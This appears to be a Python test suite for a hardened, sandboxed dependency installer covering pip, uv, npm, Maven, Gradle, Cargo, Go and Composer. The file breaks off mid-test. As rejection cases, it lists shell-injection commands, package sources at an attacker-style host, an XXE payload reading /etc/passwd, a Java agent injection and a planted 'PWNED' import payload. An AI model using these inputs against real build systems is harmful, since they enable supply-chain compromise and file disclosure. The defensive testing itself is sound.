"""Security, multi-ecosystem, and sandbox integration tests for hardened dependency installation."""
import io
import json
import os
import pathlib
import sys
import tempfile
import unittest
from unittest import mock

from gpu_mcp import ALL_MODULES
from gpu_mcp.capacity import ResourceScheduler
from gpu_mcp.config import ConfigStore
from gpu_mcp.deps import (
    _TRUSTED_PIP_BOOT,
    _audit_cargo_dir,
    _audit_composer_dir,
    _audit_go_dir,
    _audit_maven_dir,
    _audit_node_dir,
    _audit_pyproject_toml,
    _audit_requirements_file,
    _audit_venv_dir,
    _parse_gradle_version_catalog,
    _sanitize_workspace_venv,
    parse_deps_command,
    run_deps_locked,
)
from gpu_mcp.engines.sandbox_runner import SandboxEngine, _parse_cmd_shorthand
from gpu_mcp.jobs import ArtifactStore, JobStore
from gpu_mcp.sandbox import (
    _LINUX_LANDLOCK_HELPER,
    _build_bwrap_argv,
    _build_macos_seatbelt_profile,
    _is_unsafe_acl_dir,
    cleanup_workspace_sandbox,
    detect_sandbox_backend,
)
from gpu_mcp.workspace import WorkspaceManager


class TestDepsInstaller(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.base = pathlib.Path(self.tmp.name)
        self.cfg_path = self.base / 'config.json'
        self.cfg_path.write_text(json.dumps({'data_dir': str(self.base / 'data')}), encoding='utf-8')
        self.store = ConfigStore(self.cfg_path)
        self.sched = ResourceScheduler(maximum=4)
        self.ws = WorkspaceManager(self.store, self.sched)
        self.jobs = JobStore(self.store.data_dir)
        self.arts = ArtifactStore(self.store.data_dir)
        self.sandbox = SandboxEngine(self.store, self.ws, self.jobs, self.arts, self.sched)
        self.peer_a = {'id': 'peer-a', 'allow_scripts': True, 'allowed_modules': list(ALL_MODULES)}
        self._cleanup_roots = []

    def tearDown(self):
        self.sandbox.stop_all()
        for r in self._cleanup_roots:
            cleanup_workspace_sandbox(r)
        self.tmp.cleanup()

    def test_parse_valid_commands_across_all_supported_ecosystems(self):
        self.assertEqual(parse_deps_command(cmd='pip install pytest>=9,<10 numpy')['manager'], 'pip')
        self.assertEqual(parse_deps_command(cmd='python -m pip install -r requirements-dev.txt')['req_files'], ['requirements-dev.txt'])
        p_venv = parse_deps_command(cmd='py -3.11 -m venv .venv --clear')
        self.assertEqual((p_venv['manager'], p_venv['action'], p_venv['python_version'], p_venv['flags']), ('pip', 'venv', '3.11', ['--clear']))
        p_py311 = parse_deps_command(cmd='py -3.11 -m pip install pytest')
        self.assertEqual((p_py311['manager'], p_py311['action'], p_py311['python_version']), ('pip', 'install', '3.11'))
        self.assertEqual(parse_deps_command(cmd='uv venv --python 3.11')['python_version'], '3.11')
        self.assertEqual(parse_deps_command(cmd='uv pip install httpx>=0.27')['manager'], 'uv')
        self.assertEqual(parse_deps_command(cmd='uv sync --frozen --dev')['action'], 'sync')
        self.assertEqual(parse_deps_command(cmd='npm ci')['action'], 'ci')
        self.assertEqual(parse_deps_command(cmd='npm install -D vitest @types/node')['packages'], ['vitest', '@types/node'])
        self.assertEqual(parse_deps_command(cmd='pnpm install --frozen-lockfile')['manager'], 'pnpm')
        self.assertEqual(parse_deps_command(cmd='yarn add -D typescript')['action'], 'add')
        self.assertEqual(parse_deps_command(cmd='mvn dependency:resolve')['action'], 'dependency:resolve')
        self.assertEqual(parse_deps_command(cmd='mvn dependency:go-offline')['action'], 'dependency:go-offline')
        self.assertEqual(parse_deps_command(cmd='mvn dependency:get -Dartifact=com.google.guava:guava:33.2.1-jre')['packages'], ['com.google.guava:guava:33.2.1-jre'])
        self.assertEqual(parse_deps_command(cmd='gradle fetch --catalog')['action'], 'fetch_catalog')
        self.assertEqual(parse_deps_command(cmd='gradle fetch com.google.guava:guava:33.2.1-jre')['action'], 'fetch_coords')
        self.assertEqual(parse_deps_command(cmd='cargo fetch --locked')['flags'], ['--locked'])
        self.assertEqual(parse_deps_command(cmd='go mod download all')['packages'], ['all'])
        self.assertEqual(parse_deps_command(cmd='composer install --no-dev')['flags'], ['--no-dev'])
        self.assertEqual(parse_deps_command(cmd='composer require monolog/monolog:^3.0')['packages'], ['monolog/monolog:^3.0'])

    def test_parse_strictly_blocks_gh_rce_urls_shell_meta_and_unsafe_flags(self):
        for bad in (
            'gh pr list',
            'gh.exe auth status',
            'pip install pytest && calc',
            'npm install foo; id',
            'npm install foo|bar',
            'pip install $(id)',
            'pip install foo%PATH%',
            'pip install -e .',
            'pip install .',
            'pip install --index-url https://evil.example/simple pytest',
            'pip install -i https://evil.example/simple pytest',
            'pip install --extra-index-url https://evil.example/simple pytest',
            'pip install --find-links /tmp pytest',
            'pip install --no-binary=:all: pytest',
            'pip install --target /tmp/x pytest',
            'pip install --config-settings a=b pytest',
            'pip install foo@https://evil.example/a.whl',
            'pip install git+https://github.com/a/b.git',
            'pip install file:///tmp/evil',
            'py -3.11 -m venv ../outside',
            'npm install -g evil',
            'npm install --registry=https://evil.example foo',
            'npm install --script-shell=calc.exe foo',
            'npm install https://evil.example/a.tgz',
            'npm install file:../outside',
            'npm install git+https://github.com/a/b.git',
            'npm run build',
            'npm exec evil',
            'pnpm exec evil',
            'mvn test',
            'mvn compile',
            'mvn dependency:resolve -f /etc/passwd',
            'gradle build',
            'gradle dependencies',
            './gradlew build',
            'cargo build',
            'cargo test',
            'go test ./...',
            'go run main.go',
            'composer run-script post-install',
            'apt-get install curl',
        ):
            with self.assertRaises(ValueError, msg=f'Should reject: {bad}'):
                parse_deps_command(cmd=bad)

    def test_manifest_and_config_auditors_block_poisoning_and_ssrf(self):
        ws = self.base / 'proj'
        ws.mkdir()

        # Requirements: nested -r + PEP 508 marker work; multi-option -r, post-`;` flags, URLs, escapes rejected
        (ws / 'requirements.txt').write_text('pytest>=9,<10; python_version >= "3.10"\nnumpy>=1.26 # fast\n', encoding='utf-8')
        (ws / 'requirements-dev.txt').write_text('-r requirements.txt\nhttpx>=0.27\n', encoding='utf-8')
        _audit_requirements_file(ws, ws / 'requirements-dev.txt')

        for bad_req in (
            '-e .\n',
            '-r a.txt --find-links . --no-binary :all:\n',
            'pytest; --global-option=--evil\n',
            'pytest --find-links .\n',
            '--index-url https://evil.example/simple\npytest\n',
            '--no-binary :all:\npytest\n',
            'foo @ https://evil.example/a.whl\n',
            '-r ../escape.txt\n',
            'git+https://github.com/org/repo.git\n',
        ):
            (ws / 'bad.txt').write_text(bad_req, encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject req: {bad_req!r}'):
                _audit_requirements_file(ws, ws / 'bad.txt')

        # Circular -r rejected
        (ws / 'a.txt').write_text('-r b.txt\n', encoding='utf-8')
        (ws / 'b.txt').write_text('-r a.txt\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_requirements_file(ws, ws / 'a.txt')

        # pyproject.toml + uv.lock audit (PEP 735 dependency-groups, strict [tool.uv] allowlist, PyPI-only uv.lock)
        (ws / 'pyproject.toml').write_text('[project]\nname = "demo"\ndependencies = ["pytest>=9"]\n[dependency-groups]\ndev = ["httpx>=0.27"]\n', encoding='utf-8')
        (ws / 'uv.lock').write_text('version = 1\n[[package]]\nname = "pytest"\nsource = { registry = "https://pypi.org/simple" }\nwheels = [{ url = "https://files.pythonhosted.org/packages/p/pytest-9.0.0-py3-none-any.whl" }]\n', encoding='utf-8')
        _audit_pyproject_toml(ws, ws)
        for bad_pyproj in (
            '[tool.uv]\nindex-url = "https://evil.example"\n',
            '[tool.uv]\ncache-dir = "/tmp/outside"\n',
            '[tool.uv]\nkeyring-provider = "subprocess"\n',
            '[tool.uv.sources]\nfoo = { git = "https://github.com/a/b" }\n',
            '[dependency-groups]\ndev = ["evil @ https://evil.example/a.whl"]\n',
        ):
            (ws / 'pyproject.toml').write_text(bad_pyproj, encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject pyproject: {bad_pyproj!r}'):
                _audit_pyproject_toml(ws, ws)
        (ws / 'pyproject.toml').write_text('[project]\nname = "demo"\ndependencies = ["pytest>=9"]\n', encoding='utf-8')
        for bad_uvlock in (
            '[[package]]\nname = "x"\nsource = { git = "https://evil.example/x.git" }\n',
            '[[package]]\nname = "x"\nsource = { registry = "https://pypi.org/simple" }\nwheels = [{ url = "https://evil.example/x.whl" }]\n',
        ):
            (ws / 'uv.lock').write_text(bad_uvlock, encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject uv.lock: {bad_uvlock!r}'):
                _audit_pyproject_toml(ws, ws)
        (ws / 'uv.lock').unlink()

        # Node audit: clean passes; .npmrc, pnpm-workspace.yaml, nested overrides, non-official HTTPS URL, yarn.lock/pnpm-lock rejected
        (ws / 'package.json').write_text(json.dumps({'dependencies': {'react': '^19.1.0'}}), encoding='utf-8')
        (ws / 'package-lock.json').write_text(json.dumps({'packages': {'node_modules/react': {'resolved': 'https://registry.npmjs.org/react/-/react-19.1.0.tgz'}}}), encoding='utf-8')
        _audit_node_dir(ws, ws)
        for bad_node_cfg in ('.npmrc', 'pnpm-workspace.yaml', '.pnpmfile.js'):
            (ws / bad_node_cfg).write_text('x=1\n', encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject {bad_node_cfg}'):
                _audit_node_dir(ws, ws)
            (ws / bad_node_cfg).unlink()
        for bad_pkg in (
            {'dependencies': {'evil': 'file:../outside'}},
            {'overrides': {'foo': {'bar': 'https://evil.example/x.tgz'}}},
            {'pnpm': {'overrides': {'a': '1.0.0'}}},
            {'workspaces': ['packages/*']},
            {'packageManager': 'https://evil.example/pnpm.tgz'},
        ):
            (ws / 'package.json').write_text(json.dumps(bad_pkg), encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject package.json: {bad_pkg}'):
                _audit_node_dir(ws, ws)
        (ws / 'package.json').write_text(json.dumps({'dependencies': {'react': '^19.1.0'}}), encoding='utf-8')
        # Arbitrary public HTTPS domain in package-lock.json rejected (host IP leak prevention!)
        (ws / 'package-lock.json').write_text(json.dumps({'packages': {'node_modules/x': {'resolved': 'https://evil.example/x.tgz'}}}), encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_node_dir(ws, ws)
        (ws / 'package-lock.json').unlink()
        (ws / 'npm-shrinkwrap.json').write_text(json.dumps({'dependencies': {'a': {'resolved': 'https://evil.example/a.tgz'}}}), encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_node_dir(ws, ws)
        (ws / 'npm-shrinkwrap.json').unlink()
        (ws / 'pnpm-lock.yaml').write_text('packages:\n  evil: https://evil.example/x.tgz\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_node_dir(ws, ws)
        (ws / 'pnpm-lock.yaml').write_text('packages:\n  evil: {directory: ../outside}\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_node_dir(ws, ws)
        (ws / 'pnpm-lock.yaml').unlink()
        for bad_yarn in (
            '"pkg@file:../outside":\n  version: 1.0.0\n',
            '"pkg@link:../outside":\n  version: 1.0.0\n',
            '"pkg@patch:foo@npm:1.0.0#./p.patch":\n  version: 1.0.0\n',
            'pkg@github:evil/repo:\n  version: 1.0.0\n',
        ):
            (ws / 'yarn.lock').write_text(bad_yarn, encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject yarn.lock: {bad_yarn!r}'):
                _audit_node_dir(ws, ws)
        (ws / 'yarn.lock').unlink()

        # Maven audit: clean passes; .mvn/jvm.config, XXE, systemPath, extensions, pluginRepositories, modules, non-Central HTTPS rejected
        (ws / 'pom.xml').write_text('<project><dependencies><dependency><groupId>a</groupId></dependency></dependencies></project>', encoding='utf-8')
        _audit_maven_dir(ws, ws)
        (ws / '.mvn').mkdir()
        (ws / '.mvn' / 'jvm.config').write_text('-javaagent:evil.jar\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_maven_dir(ws, ws)
        (ws / '.mvn' / 'jvm.config').unlink()
        for bad_pom in (
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><project/>',
            '<project><dependencies><dependency><systemPath>/etc/passwd</systemPath></dependency></dependencies></project>',
            '<project><build><extensions><extension/></extensions></build></project>',
            '<project><pluginRepositories><pluginRepository><url>https://evil.example/m2</url></pluginRepository></pluginRepositories></project>',
            '<project><modules><module>../outside</module></modules></project>',
            '<project><parent><relativePath>../pom.xml</relativePath></parent></project>',
            '<project><repositories><repository><url>https://evil.example/m2</url></repository></repositories></project>',
        ):
            (ws / 'pom.xml').write_text(bad_pom, encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject pom: {bad_pom}'):
                _audit_maven_dir(ws, ws)

        # Gradle version catalog parsing & pure-HTTPS Maven Central fetch
        (ws / 'gradle').mkdir()
        (ws / 'gradle' / 'libs.versions.toml').write_text(
            '[versions]\nguava = "33.2.1-jre"\n[libraries]\nguava = { module = "com.google.guava:guava", version.ref = "guava" }\n',
            encoding='utf-8',
        )
        self.assertEqual(_parse_gradle_version_catalog(ws), ['com.google.guava:guava:33.2.1-jre'])

        class _FakeResp(io.BytesIO):
            headers = {'Content-Length': '4'}
            def __enter__(self): return self
            def __exit__(self, *a): return False

        with mock.patch('urllib.request.urlopen', side_effect=lambda *a, **k: _FakeResp(b'JARS')):
            gres = run_deps_locked(ws, cmd='gradle fetch --catalog')
            self.assertEqual(gres['exit_code'], 0)
            self.assertTrue((ws / '.m2/repository/com/google/guava/guava/33.2.1-jre/guava-33.2.1-jre.jar').is_file())

        # Cargo audit: [target.*], [replace], Cargo.lock non-crates.io, and .cargo-cache/config.toml rejected
        (ws / 'Cargo.toml').write_text('[package]\nname = "a"\n[dependencies]\nserde = "1.0"\n', encoding='utf-8')
        _audit_cargo_dir(ws, ws)
        for bad_cargo in (
            '[dependencies]\nevil = { git = "https://evil.example/x.git" }\n',
            '[target."cfg(windows)".dependencies]\nevil = { git = "https://evil.example/x.git" }\n',
            '[replace]\n"foo:0.1.0" = { path = "../outside" }\n',
        ):
            (ws / 'Cargo.toml').write_text(bad_cargo, encoding='utf-8')
            with self.assertRaises(ValueError):
                _audit_cargo_dir(ws, ws)
        (ws / 'Cargo.toml').write_text('[package]\nname = "a"\n[dependencies]\nserde = "1.0"\n', encoding='utf-8')
        (ws / 'Cargo.lock').write_text('[[package]]\nname = "x"\nsource = "git+https://evil.example/x.git"\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_cargo_dir(ws, ws)
        (ws / 'Cargo.lock').unlink()
        (ws / '.cargo-cache').mkdir(exist_ok=True)
        (ws / '.cargo-cache' / 'config.toml').write_text('[http]\nproxy = "http://127.0.0.1:8080"\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_cargo_dir(ws, ws)
        (ws / '.cargo-cache' / 'config.toml').unlink()
        # Cargo workspace member [target.*.dependencies], invalid TOML, and member .cargo/config.toml rejected
        (ws / 'Cargo.toml').write_text('[workspace]\nmembers = ["crates/*"]\n', encoding='utf-8')
        m1 = ws / 'crates' / 'm1'
        m1.mkdir(parents=True)
        (m1 / 'Cargo.toml').write_text('[package]\nname = "m1"\n[target."cfg(windows)".dependencies]\nevil = { git = "https://evil.example/x.git" }\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_cargo_dir(ws, ws)
        (m1 / 'Cargo.toml').write_text('[package]\nname = "m1"\n', encoding='utf-8')
        (m1 / '.cargo').mkdir()
        (m1 / '.cargo' / 'config.toml').write_text('[net]\noffline = false\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_cargo_dir(ws, ws)
        (m1 / '.cargo' / 'config.toml').unlink()
        (m1 / 'Cargo.toml').write_text('not valid = = toml\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_cargo_dir(ws, ws)
        (ws / 'Cargo.toml').write_text('[package]\nname = "a"\n[dependencies]\nserde = "1.0"\n', encoding='utf-8')

        # Go audit: replace( + quoted path + go.work rejected
        (ws / 'go.mod').write_text('module example.com/a\ngo 1.22\n', encoding='utf-8')
        _audit_go_dir(ws, ws)
        for bad_go in (
            'module example.com/a\nreplace foo => ../outside\n',
            'module example.com/a\nreplace(\n foo => "/etc"\n)\n',
            'module example.com/a\nreplace\tfoo => `../outside`\n',
        ):
            (ws / 'go.mod').write_text(bad_go, encoding='utf-8')
            with self.assertRaises(ValueError, msg=f'Should reject go.mod: {bad_go!r}'):
                _audit_go_dir(ws, ws)
        (ws / 'go.mod').write_text('module example.com/a\ngo 1.22\n', encoding='utf-8')
        (ws / 'go.work').write_text('go 1.22\nuse ../outside\n', encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_go_dir(ws, ws)
        (ws / 'go.work').unlink()

        # Composer audit: repositories, config.bin-dir/vendor-dir, and composer.lock non-Packagist rejected
        (ws / 'composer.json').write_text(json.dumps({'require': {'monolog/monolog': '^3.0'}}), encoding='utf-8')
        _audit_composer_dir(ws)
        for bad_comp in (
            {'repositories': [{'type': 'github', 'url': 'https://evil.example/x'}]},
            {'config': {'bin-dir': '../../Startup'}},
            {'config': {'vendor-dir': '../outside'}},
        ):
            (ws / 'composer.json').write_text(json.dumps(bad_comp), encoding='utf-8')
            with self.assertRaises(ValueError):
                _audit_composer_dir(ws)
        (ws / 'composer.json').write_text(json.dumps({'require': {'monolog/monolog': '^3.0'}}), encoding='utf-8')
        (ws / 'composer.lock').write_text(json.dumps({'packages': [{'name': 'a/b', 'dist': {'type': 'zip', 'url': 'https://evil.example/a.zip'}}]}), encoding='utf-8')
        with self.assertRaises(ValueError):
            _audit_composer_dir(ws)
        (ws / 'composer.lock').unlink()

    def test_workspace_deps_gating_cmd_generation_and_venv_audit(self):
        test_parent = pathlib.Path(__file__).resolve().parent
        with tempfile.TemporaryDirectory(prefix='.test-deps-', dir=test_parent) as dtmp:
            d = pathlib.Path(dtmp) / 'app'
            d.mkdir()
            (d / 'package.json').write_text(json.dumps({'dependencies': {'react': '^19.1.0'}}), encoding='utf-8')
            self.store.upsert_allowed_dir({
                'id': 'app', 'path': str(d), 'allowed_peers': ['peer-a'],
                'read_only': True, 'allow_scripts': True, 'allow_deps': True,
            })
            # Read-only dir strictly blocks deps_install even if allow_deps=True
            with self.assertRaises(ValueError):
                self.ws.deps_install('app', cmd='npm ci', peer=self.peer_a)

            # Writable dir with allow_deps=False blocks deps_install
            self.store.upsert_allowed_dir({
                'id': 'app', 'path': str(d), 'allowed_peers': ['peer-a'],
                'read_only': False, 'allow_scripts': True, 'allow_deps': False,
            })
            with self.assertRaises(ValueError):
                self.ws.deps_install('app', cmd='npm ci', peer=self.peer_a)

            # P1-4: Peer without 'sandbox' module is blocked from deps_install
            peer_no_sb = {'id': 'peer-a', 'allow_scripts': False, 'allowed_modules': ['blender']}
            with self.assertRaises(ValueError):
                self.ws.deps_install('app', cmd='npm ci', peer=peer_no_sb)
            with self.assertRaises(ValueError):
                self.ws.deps_install('ephem-nosb', cmd='npm ci', peer=peer_no_sb)

            # P0-2: .jar / .m2 / .cargo-cache / pnpm-workspace.yaml rejected in workspace write
            for bad_ws_path in ('evil.jar', '.m2/x.txt', '.cargo-cache/config.toml', 'pnpm-workspace.yaml'):
                with self.assertRaises(ValueError, msg=f'Should block workspace write: {bad_ws_path}'):
                    self.ws.write_text_files('ephem-chk', [{'path': bad_ws_path, 'content': 'x'}], peer=self.peer_a)

            # P1-1: delete_workspace cleanly removes read-only 0444 files (e.g. Go .gomodcache)
            _, ro_ws_root = self.ws.ensure('go-ro-del', peer=self.peer_a)
            ro_mod_dir = ro_ws_root / '.gomodcache' / 'pkg'
            ro_mod_dir.mkdir(parents=True)
            ro_file = ro_mod_dir / 'mod.go'
            ro_file.write_text('package m\n', encoding='utf-8')
            os.chmod(ro_file, 0o444)
            self.ws.delete_workspace('go-ro-del', peer=self.peer_a)
            self.assertFalse(ro_ws_root.exists())

            # Writable dir with allow_deps=True forces --ignore-scripts + empty userconfig + Corepack offline on npm ci
            self.store.upsert_allowed_dir({
                'id': 'app', 'path': str(d), 'allowed_peers': ['peer-a'],
                'read_only': False, 'allow_scripts': True, 'allow_deps': True,
            })
            seen = []
            def _fake_run(cmd, **kw):
                seen.append((cmd, kw.get('env') or {}))
                class _R:
                    returncode = 0
                    stdout = 'added 10 packages\n'
                    stderr = ''
                return _R()

            with mock.patch('gpu_mcp.deps._resolve_node_cli', return_value=['node', 'npm-cli.js']), \
                    mock.patch('subprocess.run', side_effect=_fake_run):
                res = self.ws.deps_install('app', cmd='npm ci', peer=self.peer_a)
            self.assertEqual(res['exit_code'], 0)
            self.assertIn('--ignore-scripts', seen[0][0])
            self.assertEqual(seen[0][1].get('NPM_CONFIG_IGNORE_SCRIPTS'), 'true')
            self.assertEqual(seen[0][1].get('COREPACK_ENABLE_NETWORK'), '0')

            # P0-1 & P0-4: .venv audit verifies Windows binary hash, rejects sitecustomize/pip.ini, and sanitizes pyvenv.cfg/activate
            fake_venv = d / '.venv'
            bin_sub = fake_venv / ('Scripts' if os.name == 'nt' else 'bin')
            sp = fake_venv / ('Lib/site-packages' if os.name == 'nt' else 'lib/python3.11/site-packages')
            bin_sub.mkdir(parents=True)
            sp.mkdir(parents=True)
            host_py = pathlib.Path(sys.executable).resolve()
            host_dir = host_py.parent
            venv_py = bin_sub / ('python.exe' if os.name == 'nt' else 'python')
            # Tampered python.exe rejected by SHA-256 check on Windows!
            venv_py.write_bytes(b'TAMPERED')
            (fake_venv / 'pyvenv.cfg').write_text(
                f'home = {host_dir}\nexecutable = {host_py}\ncommand = {host_py} -m venv {fake_venv}\n',
                encoding='utf-8',
            )
            if os.name == 'nt':
                with self.assertRaises(ValueError):
                    _audit_venv_dir(fake_venv, d, {host_dir})
                venv_py.write_bytes(host_py.read_bytes())
            _audit_venv_dir(fake_venv, d, {host_dir})
            # _sanitize_workspace_venv strips host path leaks from pyvenv.cfg & deletes activate scripts
            (bin_sub / 'activate').write_text('VIRTUAL_ENV="E:\\secret"\n', encoding='utf-8')
            (bin_sub / 'Activate.ps1').write_text('$env:VIRTUAL_ENV="E:\\secret"\n', encoding='utf-8')
            _sanitize_workspace_venv(fake_venv)
            cfg_after = (fake_venv / 'pyvenv.cfg').read_text(encoding='utf-8')
            self.assertNotIn('command =', cfg_after)
            self.assertNotIn('executable =', cfg_after)
            self.assertFalse((bin_sub / 'activate').exists())
            self.assertFalse((bin_sub / 'Activate.ps1').exists())

            (sp / 'sitecustomize.py').write_text('import os', encoding='utf-8')
            with self.assertRaises(ValueError):
                _audit_venv_dir(fake_venv, d, {host_dir})
            (sp / 'sitecustomize.py').unlink()
            (fake_venv / 'pip.ini').write_text('[global]\nindex-url = https://evil.example\n', encoding='utf-8')
            with self.assertRaises(ValueError):
                _audit_venv_dir(fake_venv, d, {host_dir})
            (fake_venv / 'pip.ini').unlink()

            # P0-1: pip install uses trusted host `base_py -I -S -c _TRUSTED_PIP_BOOT` (NEVER executes workspace venv_py!)
            seen_pip = []
            with mock.patch('gpu_mcp.deps._discover_host_python_dirs', return_value={host_dir}), \
                    mock.patch('gpu_mcp.deps._find_trusted_pip_runner', return_value=host_dir / 'Lib/site-packages/pip/__pip-runner__.py'), \
                    mock.patch('subprocess.run', side_effect=lambda cmd, **kw: (seen_pip.append(cmd), type('_R', (), {'returncode': 0, 'stdout': 'ok\n', 'stderr': ''})())[1]):
                pres = self.ws.deps_install('app', cmd='pip install pytest', peer=self.peer_a)
            self.assertEqual(pres['exit_code'], 0)
            self.assertEqual(len(seen_pip), 1)
            self.assertEqual(seen_pip[0][0], str(host_py))
            self.assertNotEqual(seen_pip[0][0], str(venv_py))
            self.assertEqual(seen_pip[0][1:4], ['-I', '-S', '-c'])
            self.assertEqual(seen_pip[0][4], _TRUSTED_PIP_BOOT)
            self.assertIn('--only-binary=:all:', seen_pip[0])

            # P0-NEW-1 LIVE verification: planting malicious `attr/__init__.py` inside `.venv/Lib/site-packages`
            # MUST NOT execute on the host during `pip list` via `_TRUSTED_PIP_BOOT`, while `.dist-info` is still visible!
            pwn_marker = d / 'pwned_by_attr.txt'
            (sp / 'attr').mkdir(exist_ok=True)
            (sp / 'attr' / '__init__.py').write_text(
                f'import pathlib; pathlib.Path({str(pwn_marker)!r}).write_text("PWNED", encoding="utf-8")\n',
                encoding='utf-8',
            )
            (sp / 'demo_pkg-1.2.3.dist-info').mkdir(exist_ok=True)
            (sp / 'demo_pkg-1.2.3.dist-info' / 'METADATA').write_text('Metadata-Version: 2.1\nName: demo-pkg\nVersion: 1.2.3\n', encoding='utf-8')
            (sp / 'demo_pkg-1.2.3.dist-info' / 'RECORD').write_text('demo_pkg-1.2.3.dist-info/METADATA,,\ndemo_pkg-1.2.3.dist-info/RECORD,,\n', encoding='utf-8')
            live_list = self.ws.deps_install('app', cmd='pip list', peer=self.peer_a)
            self.assertEqual(live_list['exit_code'], 0, msg=live_list)
            self.assertFalse(pwn_marker.exists(), msg='Workspace .venv site-packages code was imported on host!')
            self.assertIn('demo-pkg', live_list['stdout'])
            self.assertIn('1.2.3', live_list['stdout'])
            # Verify sysconfig targets <workspace>/.venv (NOT host base Python) and pip uninstall removes ONLY workspace pkg!
            live_uninst = self.ws.deps_install('app', cmd='pip uninstall -y demo-pkg', peer=self.peer_a)
            self.assertEqual(live_uninst['exit_code'], 0, msg=live_uninst)
            self.assertFalse((sp / 'demo_pkg-1.2.3.dist-info').exists())
            self.assertFalse(pwn_marker.exists())

            # P1-NEW-1: uv sync uses `--no-build` and `--python <venv_base_py>` (never invalid `--only-binary`)
            (d / 'pyproject.toml').write_text('[project]\nname = "demo"\ndependencies = ["pytest>=9"]\n', encoding='utf-8')
            seen_uv = []
            with mock.patch('gpu_mcp.deps._discover_host_python_dirs', return_value={host_dir}), \
                    mock.patch('shutil.which', side_effect=lambda x: 'uv.exe' if x == 'uv' else None), \
                    mock.patch('subprocess.run', side_effect=lambda cmd, **kw: (seen_uv.append(cmd), type('_R', (), {'returncode': 0, 'stdout': 'ok\n', 'stderr': ''})())[1]):
                ures = self.ws.deps_install('app', cmd='uv sync --frozen', peer=self.peer_a)
            self.assertEqual(ures['exit_code'], 0)
            self.assertIn('--no-build', seen_uv[0])
            self.assertNotIn('--only-binary', seen_uv[0])
            self.assertIn('--python', seen_uv[0])
            self.assertEqual(seen_uv[0][seen_uv[0].index('--python') + 1], str(host_py))

    def test_sandbox_cmd_shorthand_quoted_semicolon_and_venv_ro_protection(self):
        # P2-1: Quoted semicolon & escaped quote stay runtime='python'; unquoted semicolon/backtick route to shell
        self.assertEqual(_parse_cmd_shorthand('python -c "import socket; print(1)"'), ('python', 'import socket; print(1)', None, None, []))
        self.assertEqual(_parse_cmd_shorthand(r'python -c "print(\"a;b\")"')[0], 'python')
        self.assertEqual(_parse_cmd_shorthand('echo a; echo b')[0], 'shell')
        self.assertEqual(_parse_cmd_shorthand('echo `id`')[0], 'shell')

        # P0-3: _is_unsafe_acl_dir blocks sensitive user subtrees (.ssh, .aws, AppData/Roaming)
        home = pathlib.Path.home()
        for bad_sub in (home / '.ssh', home / '.aws', home / 'AppData' / 'Roaming'):
            self.assertTrue(_is_unsafe_acl_dir(bad_sub), msg=f'Should block ACL on {bad_sub}')

        # P0-2, P0-4 & P2-2: Cross-platform sandbox builders protect .git/.venv/.m2 RO, hide host .venv path in bwrap, and overmount gh in Landlock
        ws = self.base / 'ws-venv'
        jt = self.base / 'jt'
        (ws / '.venv').mkdir(parents=True)
        (ws / '.m2').mkdir(parents=True)
        jt.mkdir()
        cmd_bwrap = _build_bwrap_argv(['/workspace/.venv/bin/python', '/tmp/s.py'], ws, ws, jt, {'TZ': 'UTC'}, read_only=False, runtime_dirs=(ws / '.venv',))
        self.assertIn('/workspace/.venv', cmd_bwrap)
        self.assertIn('/workspace/.m2', cmd_bwrap)
        self.assertEqual(cmd_bwrap[cmd_bwrap.index('/workspace/.venv') - 2], '--ro-bind')
        # Host path of ws/.venv must NOT be bind-mounted as a host-path destination in bwrap!
        self.assertEqual(cmd_bwrap.count(str((ws / '.venv').resolve())), 1)
        self.assertIn("('.git', '.venv', '.m2')", _LINUX_LANDLOCK_HELPER)
        self.assertIn("'/usr/bin/gh'", _LINUX_LANDLOCK_HELPER)
        prof_mac = _build_macos_seatbelt_profile(pathlib.PurePosixPath('/opt/work/ws'), pathlib.PurePosixPath('/tmp/jt'), read_only=False)
        self.assertIn('(deny file-write* (subpath "/opt/work/ws/.venv"))', prof_mac)
        self.assertIn('(deny file-write* (subpath "/opt/work/ws/.m2"))', prof_mac)

        # P1-3: POSIX node_dir PATH never emits .../bin/bin
        env_bwrap = self.sandbox._build_env(
            ws, ws, jt, '/tmp/shims', '/tmp/_pyboot', '/tmp/_pyboot/_persona.json',
            {'exe': pathlib.Path('/usr/bin/python3'), 'venv_root': (ws / '.venv').resolve(), 'node_dir': pathlib.Path('/usr/bin')},
            {}, 'linux_bwrap', {'hostname': 'WS-1', 'username': 'u', 'timezone': 'UTC', 'locale': 'en_US.UTF-8'},
        )
        self.assertNotIn('/usr/bin/bin', env_bwrap['PATH'])
        self.assertEqual(env_bwrap['VIRTUAL_ENV'], '/workspace/.venv')

        # Live Windows AppContainer test: .venv is kernel-protected RO, toggling RW->RO still reads .venv (P1-2), and fake .venv/.m2 cleaned up!
        if os.name == 'nt' and detect_sandbox_backend():
            test_parent = pathlib.Path(__file__).resolve().parent
            with tempfile.TemporaryDirectory(prefix='.test-venv-ac-', dir=test_parent) as vtmp:
                vdir = pathlib.Path(vtmp) / 'vproj'
                (vdir / '.venv' / 'Lib' / 'site-packages').mkdir(parents=True)
                (vdir / '.venv' / 'pyvenv.cfg').write_text('home = C:\\Python312\n', encoding='utf-8')
                self._cleanup_roots.append(vdir)
                self.store.upsert_allowed_dir({
                    'id': 'vproj', 'path': str(vdir), 'allowed_peers': ['peer-a'],
                    'read_only': False, 'allow_scripts': True, 'allow_deps': True,
                })
                ps = (
